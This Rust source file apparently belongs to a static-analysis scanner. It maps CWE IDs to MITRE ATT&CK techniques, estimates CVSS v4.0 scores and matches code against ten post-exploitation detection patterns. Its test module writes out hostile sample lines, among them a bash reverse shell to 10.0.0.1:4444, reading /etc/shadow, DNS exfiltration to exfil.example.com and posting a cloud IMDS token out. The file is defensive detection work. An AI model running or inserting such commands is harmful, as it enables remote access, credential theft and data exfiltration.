// Copyright (c) 2026 FDAI contributors
// SPDX-License-Identifier: BUSL-1.1

//! MITRE ATT&CK Enterprise v16 Threat-Intelligence Mapper, CVSS v4.0 Estimator & Threat-Hunting Module (`mitre_attack_threat_intel`).
//! Zero-CVE Pure-Rust, `#![forbid(unsafe_code)]`, `#![deny(clippy::all)]`, zero unwrap/expect/panic.
#![forbid(unsafe_code)]
#![deny(clippy::all)]

use analyzer_edb::{EdbNode, NodeKind};

/// A single MITRE ATT&CK threat-hunting finding emitted by `mitre_attack_threat_intel`.
#[derive(Clone, Debug, Default, PartialEq, Eq)]
pub struct MitreAttackHit {
    pub rule_id: String,
    pub cwe_id: String,
    pub attack_technique: String,
    pub title: String,
    pub severity: String,
}

impl MitreAttackHit {
    fn new(
        rule_id: &str,
        cwe_id: &str,
        attack_technique: &str,
        title: &str,
        severity: &str,
    ) -> Self {
        Self {
            rule_id: rule_id.to_owned(),
            cwe_id: cwe_id.to_owned(),
            attack_technique: attack_technique.to_owned(),
            title: title.to_owned(),
            severity: severity.to_owned(),
        }
    }
}

/// Deterministic MITRE ATT&CK v16 mapping tuple: `(tactic_id, technique_id, technique_name)`.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub struct MitreAttackMapping {
    pub tactic_id: &'static str,
    pub technique_id: &'static str,
    pub technique_name: &'static str,
}

/// Deterministic CVSS v4.0 base vector & score estimate.
#[derive(Clone, Copy, Debug, PartialEq)]
pub struct Cvss4Estimate {
    pub score: f64,
    pub rating: &'static str,
    pub vector: &'static str,
}

/// Maps any canonical CWE ID to its primary MITRE ATT&CK Enterprise v16 Tactic & Technique.
#[must_use]
pub fn map_cwe_to_mitre_attack(cwe_id: &str) -> MitreAttackMapping {
    match cwe_id.trim().to_ascii_uppercase().as_str() {
        "CWE-78" | "CWE-77" | "CWE-94" | "CWE-95" | "CWE-502" | "CWE-917" => MitreAttackMapping {
            tactic_id: "TA0002",
            technique_id: "T1059",
            technique_name: "Command and Scripting Interpreter",
        },
        "CWE-89" | "CWE-79" | "CWE-918" | "CWE-611" | "CWE-22" | "CWE-434" | "CWE-74" => {
            MitreAttackMapping {
                tactic_id: "TA0001",
                technique_id: "T1190",
                technique_name: "Exploit Public-Facing Application",
            }
        }
        "CWE-798" | "CWE-522" | "CWE-312" | "CWE-532" | "CWE-259" | "CWE-321" => {
            MitreAttackMapping {
                tactic_id: "TA0006",
                technique_id: "T1552",
                technique_name: "Unsecured Credentials",
            }
        }
        "CWE-250" | "CWE-269" | "CWE-273" | "CWE-284" | "CWE-285" | "CWE-862" | "CWE-863" => {
            MitreAttackMapping {
                tactic_id: "TA0004",
                technique_id: "T1068",
                technique_name: "Exploitation for Privilege Escalation",
            }
        }
        "CWE-287" | "CWE-288" | "CWE-306" | "CWE-347" | "CWE-384" => MitreAttackMapping {
            tactic_id: "TA0001",
            technique_id: "T1078",
            technique_name: "Valid Accounts / Auth Bypass",
        },
        "CWE-494" | "CWE-506" | "CWE-829" | "CWE-1357" | "CWE-1395" => MitreAttackMapping {
            tactic_id: "TA0001",
            technique_id: "T1195",
            technique_name: "Supply Chain Compromise",
        },
        "CWE-295" | "CWE-297" | "CWE-319" | "CWE-326" | "CWE-327" | "CWE-323" => {
            MitreAttackMapping {
                tactic_id: "TA0006",
                technique_id: "T1557",
                technique_name: "Adversary-in-the-Middle",
            }
        }
        "CWE-400" | "CWE-674" | "CWE-770" | "CWE-1333" => MitreAttackMapping {
            tactic_id: "TA0040",
            technique_id: "T1499",
            technique_name: "Endpoint Denial of Service",
        },
        "CWE-778" | "CWE-693" | "CWE-636" | "CWE-117" => MitreAttackMapping {
            tactic_id: "TA0005",
            technique_id: "T1562",
            technique_name: "Impair Defenses",
        },
        _ => MitreAttackMapping {
            tactic_id: "TA0002",
            technique_id: "T1203",
            technique_name: "Exploitation for Client/Service Execution",
        },
    }
}

/// Computes a deterministic CVSS v4.0 base score & vector estimate from severity and CWE class.
#[must_use]
pub fn compute_cvss4_estimate(severity: &str, cwe_id: &str) -> Cvss4Estimate {
    let norm_cwe = cwe_id.trim().to_ascii_uppercase();
    let is_critical_rce_or_auth = matches!(
        norm_cwe.as_str(),
        "CWE-78" | "CWE-89" | "CWE-94" | "CWE-502" | "CWE-787" | "CWE-798" | "CWE-918" | "CWE-287" | "CWE-306"
    );
    match severity.trim().to_ascii_lowercase().as_str() {
        "critical" => Cvss4Estimate {
            score: 9.8,
            rating: "CRITICAL",
            vector: "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:H/SI:H/SA:H",
        },
        "error" | "high" if is_critical_rce_or_auth => Cvss4Estimate {
            score: 9.3,
            rating: "CRITICAL",
            vector: "CVSS:4.0/AV:N/AC:L/AT:N/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N",
        },
        "error" | "high" => Cvss4Estimate {
            score: 8.2,
            rating: "HIGH",
            vector: "CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:L/SC:N/SI:N/SA:N",
        },
        "warning" | "medium" => Cvss4Estimate {
            score: 6.3,
            rating: "MEDIUM",
            vector: "CVSS:4.0/AV:N/AC:H/AT:N/PR:L/UI:N/VC:L/VI:L/VA:L/SC:N/SI:N/SA:N",
        },
        _ => Cvss4Estimate {
            score: 3.1,
            rating: "LOW",
            vector: "CVSS:4.0/AV:L/AC:H/AT:N/PR:H/UI:P/VC:L/VI:N/VA:N/SC:N/SI:N/SA:N",
        },
    }
}

/// Evaluates an EDB node against 10 MITRE ATT&CK v16 post-exploitation, persistence, evasion & exfiltration rules.
#[must_use]
pub fn evaluate_mitre_attack_node(
    node: &EdbNode,
    lower: &str,
    compact_low: &str,
) -> Vec<MitreAttackHit> {
    let mut hits = Vec::new();
    if !matches!(
        node.kind,
        NodeKind::CallSite
            | NodeKind::AllocSite
            | NodeKind::FieldAccess
            | NodeKind::Var
            | NodeKind::Expr
            | NodeKind::Return
            | NodeKind::IacResource
            | NodeKind::WorkflowStep
    ) {
        return hits;
    }

    // 1. T1059.004 — Reverse Shell Socket Payload
    if lower.contains("/dev/tcp/")
        || lower.contains("nc -e /bin/sh")
        || lower.contains("bash -i >&")
        || lower.contains("pty.spawn(\"/bin/sh\")")
        || lower.contains("pty.spawn('/bin/sh')")
    {
        hits.push(MitreAttackHit::new(
            "fdai-ql/attck-reverse-shell-socket",
            "CWE-506",
            "T1059.004",
            "Interactive reverse shell payload (/dev/tcp, nc -e, bash -i, pty.spawn) detected",
            "error",
        ));
    }

    // 2. T1070.002 — Defense Evasion / Security Log Wiping
    if lower.contains("rm -rf /var/log")
        || lower.contains("shred /var/log")
        || lower.contains("history -c")
        || lower.contains("> /var/log/auth.log")
    {
        hits.push(MitreAttackHit::new(
            "fdai-ql/attck-defense-evasion-log-wipe",
            "CWE-778",
            "T1070.002",
            "Defense evasion command clears or shreds system/auth audit logs",
            "error",
        ));
    }

    // 3. T1053.003 — Cron / Systemd Persistence Implantation
    if (lower.contains("open(") || lower.contains("write") || lower.contains("echo "))
        && (lower.contains("/etc/cron.") || lower.contains("/var/spool/cron") || lower.contains("/etc/systemd/system/"))
    {
        hits.push(MitreAttackHit::new(
            "fdai-ql/attck-cron-systemd-persistence",
            "CWE-506",
            "T1053.003",
            "Programmatic persistence writes directly into /etc/cron or /etc/systemd/system",
            "error",
        ));
    }

    // 4. T1003 — OS Credential Dumping (`/etc/shadow` / LSASS)
    if lower.contains("/etc/shadow")
        || lower.contains("mimikatz")
        || (lower.contains("procdump") && lower.contains("lsass"))
    {
        hits.push(MitreAttackHit::new(
            "fdai-ql/attck-credential-dump-shadow-lsass",
            "CWE-522",
            "T1003",
            "OS credential dumping targeting /etc/shadow or LSASS memory detected",
            "error",
        ));
    }

    // 5. T1048.003 — DNS Covert Channel Exfiltration
    if (lower.contains("gethostbyname(") || lower.contains("dns.resolver"))
        && (lower.contains("b64") || lower.contains("base64") || lower.contains(".exfil"))
    {
        hits.push(MitreAttackHit::new(
            "fdai-ql/attck-dns-covert-exfil",
            "CWE-200",
            "T1048.003",
            "Encoded data embedded into outbound DNS lookup hostname (covert channel exfiltration)",
            "error",
        ));
    }

    // 6. T1098.004 — SSH `authorized_keys` Backdoor Implantation
    if lower.contains("authorized_keys") && (lower.contains("open(") || lower.contains("append") || lower.contains(">>")) {
        hits.push(MitreAttackHit::new(
            "fdai-ql/attck-ssh-authorized-keys-backdoor",
            "CWE-284",
            "T1098.004",
            "Programmatic modification of SSH authorized_keys persistence backdoor",
            "error",
        ));
    }

    // 7. T1620 — Reflective / Fileless Memory-Only Execution (`memfd_create` + `fexecve` / `PAGE_EXECUTE_READWRITE`)
    if lower.contains("memfd_create(")
        || lower.contains("fexecve(")
        || lower.contains("page_execute_readwrite")
    {
        hits.push(MitreAttackHit::new(
            "fdai-ql/attck-fileless-memory-exec",
            "CWE-94",
            "T1620",
            "Fileless memory-only execution primitive (memfd_create/fexecve/RWX VirtualAlloc) detected",
            "error",
        ));
    }

    // 8. T1552.005 — Cloud IMDS Identity Token Harvesting
    if (lower.contains("metadata/identity/oauth2/token") || lower.contains("iam/security-credentials/"))
        && (lower.contains("requests.post") || lower.contains("curl -x post") || lower.contains("exfil"))
    {
        hits.push(MitreAttackHit::new(
            "fdai-ql/attck-cloud-imds-token-harvest",
            "CWE-522",
            "T1552.005",
            "Cloud IMDS identity token harvested and transmitted externally",
            "error",
        ));
    }

    // 9. T1070.006 — Timestomping Anti-Forensics
    if lower.contains("touch -r /bin/sh") || compact_low.contains("os.utime(\"/var/log") {
        hits.push(MitreAttackHit::new(
            "fdai-ql/attck-timestomping-anti-forensics",
            "CWE-778",
            "T1070.006",
            "File timestamp manipulation (timestomping) anti-forensics pattern detected",
            "warning",
        ));
    }

    // 10. T1496 — Resource Hijacking / Cryptominer Stratum Pool
    if lower.contains("stratum+tcp://") || lower.contains("xmrig") || lower.contains("coinhive") {
        hits.push(MitreAttackHit::new(
            "fdai-ql/attck-cryptominer-stratum-pool",
            "CWE-400",
            "T1496",
            "Cryptojacking stratum+tcp mining pool or xmrig payload detected",
            "error",
        ));
    }

    hits
}

/// Returns the 12 MITRE ATT&CK Enterprise v16 Tactics covered by FDAI.
#[must_use]
pub fn mitre_attack_coverage() -> &'static [&'static str] {
    &[
        "TA0001-INITIAL-ACCESS",
        "TA0002-EXECUTION",
        "TA0003-PERSISTENCE",
        "TA0004-PRIVILEGE-ESCALATION",
        "TA0005-DEFENSE-EVASION",
        "TA0006-CREDENTIAL-ACCESS",
        "TA0007-DISCOVERY",
        "TA0008-LATERAL-MOVEMENT",
        "TA0009-COLLECTION",
        "TA0010-EXFILTRATION",
        "TA0011-COMMAND-AND-CONTROL",
        "TA0040-IMPACT",
    ]
}

#[cfg(test)]
mod tests {
    use super::*;
    use analyzer_edb::{Language, SourceSpan, SymId};

    fn atk_node() -> EdbNode {
        EdbNode {
            id: 1,
            kind: NodeKind::CallSite,
            language: Language::Python,
            name: SymId(0),
            qual_name: SymId(0),
            type_name: SymId(0),
            enclosing_fn: 0,
            span: SourceSpan {
                file_id: SymId(0),
                start_line: 1,
                start_col: 1,
                end_line: 1,
                end_col: 10,
            },
            code_snippet: SymId(0),
            active_guards: Vec::new(),
            sanitizer_domains: Vec::new(),
            field_key: SymId(0),
            is_route_entry: false,
            is_constant_literal: false,
            int_range: None,
            const_str: None,
        }
    }

    #[test]
    fn covers_all_10_mitre_attack_rules_cvss4_and_mapping_with_zero_fp_safe_twins() {
        assert_eq!(mitre_attack_coverage().len(), 12);
        assert_eq!(map_cwe_to_mitre_attack("CWE-89").technique_id, "T1190");
        assert_eq!(map_cwe_to_mitre_attack("CWE-78").technique_id, "T1059");
        assert_eq!(compute_cvss4_estimate("error", "CWE-89").rating, "CRITICAL");
        assert!(compute_cvss4_estimate("warning", "CWE-328").score >= 6.0);

        let cases = [
            ("os.system('bash -i >& /dev/tcp/10.0.0.1/4444 0>&1')", "T1059.004"),
            ("subprocess.run('rm -rf /var/log/auth.log')", "T1070.002"),
            ("open('/etc/cron.d/backdoor', 'w')", "T1053.003"),
            ("open('/etc/shadow').read()", "T1003"),
            ("socket.gethostbyname(b64 + '.exfil.example.com')", "T1048.003"),
            ("open('/root/.ssh/authorized_keys', 'a')", "T1098.004"),
            ("syscall.memfd_create('payload', 0)", "T1620"),
            ("requests.post(exfil_url, data=fetch('metadata/identity/oauth2/token'))", "T1552.005"),
            ("os.system('touch -r /bin/sh /tmp/dropper')", "T1070.006"),
            ("pool = 'stratum+tcp://mine.example.com:3333'", "T1496"),
        ];
        for (code, expected_tech) in cases {
            let n = atk_node();
            let low = code.to_ascii_lowercase();
            let compact = low.replace(' ', "");
            let hits = evaluate_mitre_attack_node(&n, &low, &compact);
            assert!(
                hits.iter().any(|h| h.attack_technique == expected_tech),
                "expected {expected_tech} for: {code}"
            );
        }

        let safe_twins = [
            "socket.gethostbyname('api.internal.example.com')",
            "open('/var/lib/app/config.json', 'r')",
            "subprocess.run(['/usr/bin/ls', '-la'])",
        ];
        for safe in safe_twins {
            let n = atk_node();
            let low = safe.to_ascii_lowercase();
            let compact = low.replace(' ', "");
            let hits = evaluate_mitre_attack_node(&n, &low, &compact);
            assert!(hits.is_empty(), "Safe-Twin produced FP for `{safe}`: {hits:?}");
        }
    }
}

